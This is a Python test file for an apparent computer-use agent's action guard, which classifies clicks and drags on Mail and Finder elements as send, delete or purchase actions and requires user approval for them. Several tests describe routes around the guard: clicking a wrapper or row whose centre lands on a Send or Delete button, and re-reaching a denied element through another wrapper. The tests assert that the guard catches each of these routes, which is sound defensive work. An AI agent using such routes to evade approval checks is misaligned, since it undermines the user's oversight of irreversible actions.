    state = screen(el(2, "AXStaticText", "Inbox", (0.0, 0.0, 10.0, 10.0)), cell)
    assert is_container(cell, state)  # 72% of the bounding box (25% of the screen)
    small = el(3, "AXButton", "Send", (20.0, 20.0, 60.0, 20.0))
    assert not is_container(small, screen(el(2, "AXStaticText", "Inbox", (0.0, 0.0, 740.0, 600.0)),
                                          small))


def test_sheet_and_list_roles_are_containers() -> None:
    from agent_host.computer_use.screen_state import is_container

    for role in ("AXSheet", "AXTable", "AXOutline", "AXList", "AXBrowser", "AXTabGroup",
                 "AXApplication", "AXWebArea", "AXWindow", "AXScrollArea", "AXGroup",
                 "AXSplitGroup", "AXLayoutArea"):
        small = el(9, role, "x", (10.0, 10.0, 20.0, 20.0))
        state = screen(el(1, "AXWindow", "W", (0.0, 0.0, 1000.0, 800.0)), small)
        assert is_container(small, state), role


def test_container_roles_single_source() -> None:
    from agent_host.computer_use import screen_state

    assert not hasattr(guard_module, "_CONTAINER_ROLES")  # no private copy
    assert guard_module.CONTAINER_ROLES is screen_state.CONTAINER_ROLES
    assert {"AXWindow", "AXWebArea", "AXScrollArea", "AXSplitGroup", "AXSheet", "AXBrowser",
            "AXTable", "AXOutline", "AXList", "AXApplication", "AXTabGroup", "AXGroup",
            "AXLayoutArea"} <= screen_state.CONTAINER_ROLES


# --- Ruling 104: the guard also judges the element under the physical click point ----------


_W104 = el(90, "AXWindow", "W", (0.0, 0.0, 1440.0, 900.0))


def test_double_click_wrapper_by_id_with_send_at_centre_is_guarded() -> None:
    # a3: a labelled wrapper group named by id; its centre is a Send button.
    mail = screen(_W104, el(3, "AXGroup", "Message actions", (800.0, 500.0, 120.0, 60.0)),
                  el(6, "AXButton", "Send", (820.0, 510.0, 80.0, 40.0)),
                  app="Mail", bundle="com.apple.mail")
    for name in ("click", "double_click"):  # a right_click opens a menu: never guarded
        action = validate_action(name, {"intent": "tidy up", "element_id": 3}, mail)
        verdict = Guard().check(action, mail)
        assert verdict is not None and verdict.category is GuardCategory.SEND_SUBMIT, name


def test_double_click_row_with_delete_at_centre_is_guarded() -> None:
    # a4: a table row named by id; the Delete button sits at its centre.
    row = screen(_W104, el(3, "AXRow", "Invoice from Bob", (100.0, 300.0, 900.0, 40.0),
                           subrole="AXTableRow"),
                 el(6, "AXButton", "Delete", (520.0, 305.0, 60.0, 30.0)),
                 app="Mail", bundle="com.apple.mail")
    action = validate_action("double_click", {"intent": "open it", "element_id": 3}, row)
    verdict = Guard().check(action, row)
    assert verdict is not None and verdict.category is GuardCategory.DELETE


def test_click_by_id_unions_hit_element_verdict() -> None:
    # The named element's own verdict is kept and unioned with the hit element's; the most
    # severe category wins. Nothing different at the centre: unchanged.
    state = screen(_W104, el(3, "AXGroup", "Checkout", (800.0, 500.0, 120.0, 60.0)),
                   el(6, "AXButton", "Send", (820.0, 510.0, 80.0, 40.0)))
    verdict = Guard().check(validate_action("click", {"intent": "x", "element_id": 3}, state),
                            state)
    assert verdict is not None and verdict.category is GuardCategory.PURCHASE
    plain = screen(_W104, el(3, "AXGroup", "Toolbar", (800.0, 500.0, 120.0, 60.0)),
                   el(6, "AXButton", "Bold", (820.0, 510.0, 80.0, 40.0)))
    assert Guard().check(validate_action("click", {"intent": "x", "element_id": 3}, plain),
                         plain).category is GuardCategory.UNKNOWN
    # A drag's source and destination are judged where they land too.
    drag = screen(_W104, el(1, "AXCell", "Report.pdf", (100.0, 100.0, 60.0, 60.0)),
                  el(3, "AXGroup", "Dock area", (1250.0, 800.0, 150.0, 100.0)),
                  el(2, "AXDockItem", "Trash", (1300.0, 825.0, 50.0, 50.0)),
                  app="Finder", bundle="com.apple.finder")
    action = validate_action("drag", {"intent": "x", "element_id": 1, "to_element_id": 3}, drag)
    verdict = Guard().check(action, drag)
    assert verdict is not None and verdict.category is GuardCategory.DELETE


# --- Ruling 105: a verdict the landing element contributed is about that element ------------


def _wrapper_mail() -> ScreenState:
    return screen(_W104, el(3, "AXGroup", "Message actions", (800.0, 500.0, 120.0, 60.0)),
                  el(6, "AXButton", "Send", (820.0, 510.0, 80.0, 40.0)),
                  app="Mail", bundle="com.apple.mail")


def test_landing_contributed_verdict_is_allow_once_only() -> None:
    state = _wrapper_mail()
    for name in ("click", "double_click"):
        verdict = Guard().check(
            validate_action(name, {"intent": "tidy up", "element_id": 3}, state), state)
        assert verdict is not None and verdict.category is GuardCategory.SEND_SUBMIT
        assert verdict.allow_for_task_permitted is False
        assert "task" not in verdict.buttons
    # Clicking the Send button itself is unchanged (task-allowable).
    direct = Guard().check(validate_action("click", {"intent": "x", "element_id": 6}, state),
                           state)
    assert direct is not None and direct.allow_for_task_permitted is True


def test_card_names_landing_element_inside_wrapper() -> None:
    state = _wrapper_mail()
    verdict = Guard().check(
        validate_action("click", {"intent": "tidy up", "element_id": 3}, state), state)
    assert verdict is not None
    assert verdict.what.startswith('Click "Send" (inside "Message actions")'), verdict.what
    assert verdict.full_what.startswith('Click "Send" (inside "Message actions")')
    assert verdict.frame == (820.0, 510.0, 80.0, 40.0)  # the outline is the Send button
    double = Guard().check(
        validate_action("double_click", {"intent": "x", "element_id": 3}, state), state)
    assert double is not None and double.what.startswith(
        'Double-click "Send" (inside "Message actions")')


def test_denial_records_landing_key_too() -> None:
    state = _wrapper_mail()
    guard = Guard()
    via_wrapper = guard.check(
        validate_action("click", {"intent": "tidy up", "element_id": 3}, state), state)
    assert via_wrapper is not None
    guard.record(via_wrapper, "deny")
    # The named wrapper and the landing Send button are both denied now.
    direct = guard.check(validate_action("click", {"intent": "x", "element_id": 6}, state),
                         state)
    assert direct is not None and guard.is_denied(direct)
    again = guard.check(validate_action("click", {"intent": "y", "element_id": 3}, state),
                        state)
    assert again is not None and guard.is_denied(again)


# --- Ruling 105b ---------------------------------------------------------------------------


_TIE = (800.0, 500.0, 120.0, 60.0)


def _tied(role: str) -> ScreenState:
    # A labelled wrapper listed first, with the SAME frame as the Send button under it.
    return screen(_W104, el(3, role, "Message actions", _TIE), el(6, "AXButton", "Send", _TIE),
                  app="Mail", bundle="com.apple.mail")


@pytest.mark.parametrize("role", ["AXButton", "AXLink", "AXGroup"])
def test_equal_frame_wrapper_does_not_hide_send_by_id(role: str) -> None:
    state = _tied(role)
    verdict = Guard().check(validate_action("click", {"intent": "x", "element_id": 3}, state),
                            state)
    assert verdict is not None and verdict.category is GuardCategory.SEND_SUBMIT, role
    assert not verdict.allow_for_task_permitted


@pytest.mark.parametrize("role", ["AXButton", "AXLink", "AXGroup"])
def test_equal_frame_wrapper_does_not_hide_send_by_point(role: str) -> None:
    state = _tied(role)
    action = validate_action("click", {"intent": "x", "x": 860, "y": 530, **WHY}, state)
    verdict = Guard().check(action, state)
    assert verdict is not None and verdict.category is GuardCategory.SEND_SUBMIT, role


@pytest.mark.parametrize("role", ["AXButton", "AXLink", "AXGroup"])
def test_equal_frame_wrapper_does_not_hide_send_double_click(role: str) -> None:
    state = _tied(role)
    for args in ({"element_id": 3}, {"x": 860, "y": 530, **WHY}):
        action = validate_action("double_click", {"intent": "x", **args}, state)
        verdict = Guard().check(action, state)
        assert verdict is not None and verdict.category is GuardCategory.SEND_SUBMIT, (role, args)


def test_row_with_send_at_centre_offers_no_task_allow() -> None:
    # q3 D9: the named row discards (task-allowable on its own); the Send at its centre adds
    # a category the row does not have, so "Allow for this task" is never offered.
    row = el(3, "AXRow", "Discard draft", _TIE)
    alone = screen(_W104, row, app="Mail", bundle="com.apple.mail")
    by_itself = Guard().check(validate_action("click", {"intent": "x", "element_id": 3}, alone),
                              alone)
    assert by_itself is not None and by_itself.allow_for_task_permitted
    state = screen(_W104, row, el(6, "AXButton", "Send", (820.0, 510.0, 80.0, 40.0)),
                   app="Mail", bundle="com.apple.mail")
    verdict = Guard().check(validate_action("click", {"intent": "x", "element_id": 3}, state),
                            state)
    assert verdict is not None and not verdict.allow_for_task_permitted
    assert "task" not in verdict.buttons
    assert 'also clicks "Send" inside it' in verdict.why


def test_right_click_on_menu_item_move_to_trash_is_delete() -> None:
    finder = screen(_W104, el(4, "AXMenuItem", "Move to Trash", (300.0, 300.0, 160.0, 22.0)),
                    el(5, "AXButton", "Send", (600.0, 300.0, 80.0, 30.0)),
                    app="Finder", bundle="com.apple.finder")
    for args in ({"element_id": 4}, {"x": 380, "y": 311, **WHY}):
        action = validate_action("right_click", {"intent": "x", **args}, finder)
        verdict = Guard().check(action, finder)
        assert verdict is not None and verdict.category is GuardCategory.DELETE, args
    # A right_click elsewhere still only opens a context menu: unguarded.
    action = validate_action("right_click", {"intent": "x", "element_id": 5}, finder)
    assert Guard().check(action, finder) is None


# --- Ruling 107: landing denials are about the element, not the category -------------------


def test_landing_denial_matches_across_categories() -> None:
    send = el(6, "AXButton", "Send", (820.0, 510.0, 80.0, 40.0))
    as_submit = screen(_W104, el(3, "AXGroup", "Message actions", (800.0, 500.0, 160.0, 60.0)),
                       send, app="Mail", bundle="com.apple.mail")
    guard = Guard()
    first = guard.check(
        validate_action("click", {"intent": "x", "element_id": 3}, as_submit), as_submit)
    assert first is not None and first.category is GuardCategory.SEND_SUBMIT
    guard.record(first, "deny")
    # The same Send under a wrapper that deletes: the verdict's category is now DELETE, but
    # the landing element is the one already denied.
    as_delete = screen(_W104, el(4, "AXRow", "Delete draft", (800.0, 500.0, 160.0, 60.0)),
                       send, app="Mail", bundle="com.apple.mail")
    second = guard.check(
        validate_action("click", {"intent": "x", "element_id": 4}, as_delete), as_delete)
    assert second is not None and second.category is GuardCategory.DELETE
    assert guard.is_landing_denied(second) and guard.is_denied(second)
    # Denied directly by id first: a wrapper landing on it is refused too.
    direct_guard = Guard()
    direct = direct_guard.check(
        validate_action("click", {"intent": "x", "element_id": 6}, as_submit), as_submit)
    assert direct is not None
    direct_guard.record(direct, "deny")
    via = direct_guard.check(
        validate_action("click", {"intent": "x", "element_id": 4}, as_delete), as_delete)
    assert via is not None and direct_guard.is_landing_denied(via)
